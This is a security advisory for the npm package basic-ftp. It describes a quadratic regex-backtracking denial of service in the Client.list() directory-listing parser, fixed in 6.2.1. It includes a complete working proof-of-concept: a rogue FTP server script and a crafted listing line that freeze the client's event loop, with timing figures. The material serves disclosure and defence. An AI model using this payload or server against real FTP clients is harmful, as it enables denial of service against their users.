---
id: "ghsa-c475-qrg2-pj4r"
title: "GHSA-c475-qrg2-pj4r: basic-ftp: Quadratic-time CPU denial of service in Client.list() Unix directory-listing parser (RE_LINE backtracking)"
aliases:
  - "GHSA-c475-qrg2-pj4r"
  - "CVE-2026-102990"
order: 79738998
ghsa:
  id: "GHSA-c475-qrg2-pj4r"
  severity: "HIGH"
  published: "2026-10-01T14:42:42Z"
  modified: "2026-10-01T14:42:43Z"
  ecosystems:
    - "npm"
  packages:
    - "basic-ftp"
  cwes:
    - "CWE-1333"
---

# GHSA-c475-qrg2-pj4r: basic-ftp: Quadratic-time CPU denial of service in Client.list() Unix directory-listing parser (RE_LINE backtracking)

| Field | Value |
| --- | --- |
| Advisory | GHSA-c475-qrg2-pj4r |
| Aliases | CVE-2026-102990 |
| GitHub severity | HIGH |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:P/PR:N/UI:N/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-1333](https://cwe.mitre.org/data/definitions/1333.html) |
| Published | 2026-10-01T14:42:42Z |
| Modified | 2026-10-01T14:42:43Z |
| Reviewed by GitHub | 2026-10-01T14:42:42Z |
| Published by NVD | 2026-09-30T20:17:26Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | basic-ftp | introduced 0, fixed 6.2.1 | \<= 6.2.0 |

## Details

#### Summary

`Client.list()` parses the server's directory listing with the Unix-style parser in `parseListUnix.js`. Its `RE_LINE` regex has two adjacent `(\S+(?:\s\S+)*)` groups (owner name, then group name) followed by a required numeric size group. When a line starts with a valid listing prefix but the tokens after it never satisfy the size and date fields, the engine backtracks over every way of splitting those tokens between the two groups before it can fail, so matching one line costs roughly O(n²) in the line's length.

The server whose directory a client lists controls that listing, so it can return one line that pins the Node.js event loop for as long as it likes. `parseList()` picks the parser from the last non-blank line only, then runs it on every line, so a normal line placed last selects the Unix parser and a crafted line earlier hits the quadratic match.

#### Proof of concept

`npm i basic-ftp && node repro.js`:

```js
const net = require("net"), ftp = require("basic-ftp");
const KB = Number(process.env.LINE_KB || 128);
const payload = "-rw-r--r-- 1 " + "a ".repeat((KB * 1024 - 13) / 2) + "!";
const listing = payload + "\r\n-rw-r--r-- 1 owner group 42 Jan 1 2020 file.txt\r\n";
const server = net.createServer(c => {
  c.setEncoding("latin1"); c.write("220 ok\r\n"); let buf = "";
  c.on("data", d => { buf += d; let i;
    while ((i = buf.indexOf("\r\n")) !== -1) {
      const cmd = buf.slice(0, i).toUpperCase(); buf = buf.slice(i + 2);
      if (cmd.startsWith("USER")) c.write("331 .\r\n");
      else if (cmd.startsWith("PASS")) c.write("230 .\r\n");
      else if (cmd.startsWith("FEAT")) c.write("211-x\r\n UTF8\r\n211 End\r\n");
      else if (cmd.startsWith("EPSV")) { const ds = net.createServer(s => { s.write(listing); s.end(); });
        ds.listen(0, "127.0.0.1", () => c.write(`229 (|||${ds.address().port}|)\r\n`)); }
      else if (cmd.startsWith("LIST")) { c.write("150 .\r\n"); setTimeout(() => c.write("226 .\r\n"), 50); }
      else c.write("200 .\r\n"); } });
});
server.listen(0, "127.0.0.1", async () => {
  const client = new ftp.Client(0);
  await client.access({ host: "127.0.0.1", port: server.address().port, user: "x", password: "y" });
  let beats = 0; const hb = setInterval(() => beats++, 1000); const t = Date.now();
  await client.list(); clearInterval(hb);
  console.log(`list() blocked ${(Date.now() - t) / 1000}s; heartbeats fired: ${beats}`);
  process.exit(0);
});
```

Prints `list() blocked 39.75s; heartbeats fired: 0`, versus ~0.06s for a normal listing. The event loop is frozen the whole time. Cost is quadratic: 32 KB ≈ 2.4s, 64 KB ≈ 9.6s, 128 KB ≈ 39s. `maxListingBytes` defaults to 40 MB, so a single line can be far larger, and ~1 MB already blocks for tens of minutes.

#### Impact

One directory listing freezes the whole process, under default options, through the primary API. This is the same "malicious FTP server causes client-side denial of service" shape as GHSA-rp42-5vxx-qpwr, also in `Client.list()` and rated high. The byte cap added there bounds memory, not the parser's CPU cost.

## References

- WEB: <https://github.com/patrickjuchli/basic-ftp/security/advisories/GHSA-c475-qrg2-pj4r>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-102990>
- WEB: <https://github.com/patrickjuchli/basic-ftp/commit/d0d9e07c56e519587bb50532ac6eadbb0cb0cfe9>
- PACKAGE: <https://github.com/patrickjuchli/basic-ftp>
- WEB: <https://github.com/patrickjuchli/basic-ftp/releases/tag/v6.2.1>
